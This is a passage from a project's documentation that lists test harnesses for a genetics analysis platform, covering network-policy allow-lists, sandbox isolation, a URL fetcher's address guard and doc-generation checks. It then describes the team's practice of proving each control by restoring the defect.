| `scripts/test-network-policies.py` | the egress and ingress allow-lists, **layer 2** of the MCP exclusion — layers 1 and 3 are asserted in genetics-mcp-server's `tests/test_mcp_server.py`, which reads the registered tool list and the import graph and so cannot be checked from a manifest — the `SANDBOX_ENABLED` pairing, the label contract — all of the *committed* union. It covers **both** pods whose NetworkPolicy is the reason they are safe: for the URL fetcher, that only chat-backend may reach it and the **sandbox may not** (a sandbox that can call the fetcher has internet egress through a proxy), that its egress is 443 with every one of the five `except` blocks present, that its KSA carries no Workload Identity annotation and mounts no token, that no credential reaches its environment in any form, and that it is distroless, non-root and read-only | the manifests and `url-fetcher/Dockerfile`; one live cluster call for the sandbox probe |
| `LIVE_POLICY_CHECK=true scripts/test-network-policies.py` | that a cluster is enforcing that union — per policy, and reporting all of them rather than the first | read-only `kubectl get` against the cluster `KUBE_CONTEXT` names |
| `scripts/test-sandbox-docs.py` | the shipped schema docs and stubs cover every view and the SDK's exported surface exactly, every default a stub signature names is defined in the same file, no placeholder survives, and the profile filter leaves no file naming a view gated away from that profile | a genetics-mcp-server checkout |
| `scripts/gen-doc-blocks.py --check` | the generated blocks of this document, `docs/project-spec.md`, `docs/chat-tool-reference.md` and `docs/adding-datasets.md` still match the code | nothing, except for the blocks read from sibling checkouts — genetics-mcp-server, and genetics-results-browser for the chat-memory piece table (`--skip-tool-blocks` leaves those alone) |
| `scripts/test-e2e-local.py` | `run_analysis` end to end against the local stack, including what an execution leaves behind | the local stack |
| `scripts/external-inputs-proving-ground.py` | that a file the suite does not host reaches an execution: the fetcher returns the bytes, refuses the address classes a dev loopback allowance must never unlock, and the bytes arrive in a per-execution directory that does not outlive the run, as files a plain overwrite refuses — the mode is not a boundary, since the child shares the supervisor's uid and can chmod a file it owns. It is the feature's acceptance test, written before the code rather than after it, so it could say what "working" meant while that was still negotiable | a loopback origin it starts itself, the local sandbox container, a signing key |
| `scripts/test-url-fetcher.py` | the guard and the fetch core, adversarially and with no network: the address classes refused before a socket opens, userinfo and the metadata endpoint by name, a leading-dot allow-list entry matching only at a label boundary, re-validation at every redirect hop, the connect-to-the-validated-IP pinning, and the byte/time/redirect caps, and that the health route's `allowed_hosts` is the guard's own list rather than a second copy of it. Every control is also **driven as the failure** against an in-process mutant of the module source, and a mutation anchor that stops matching exits 2 rather than passing quietly | nothing: a loopback origin, a stubbed resolver, and a `create_connection` that refuses every other destination |
| `sandbox/build-checks.py` | the final image's properties, from the builder stage | the image build |

Two conventions run through those harnesses and are what make them evidence rather than
ritual. **A control is driven as the failure**: every group that asserts a hazard is closed also
restores the defect — usually by swapping in the pre-fix source, selected by a
`SUPERVISOR_TEST_*` environment variable — and asserts the same probe then goes red. Several of
those checks passed vacuously before their control existed. And **anything about a hang is
driven on a thread with a deadline**, so a regression fails the check rather than wedging the
harness.

What is **not** covered: the live connection test from the mcp-server pod to the sandbox
Service. It needs a deployed cluster and has not been run. The other member of that pair —
whether this dataplane enforces egress to a link-local address — no longer belongs here: it was
measured from inside the running pod and the drop held, with the substrate that makes the
result reproducible recorded beside it in section 3.
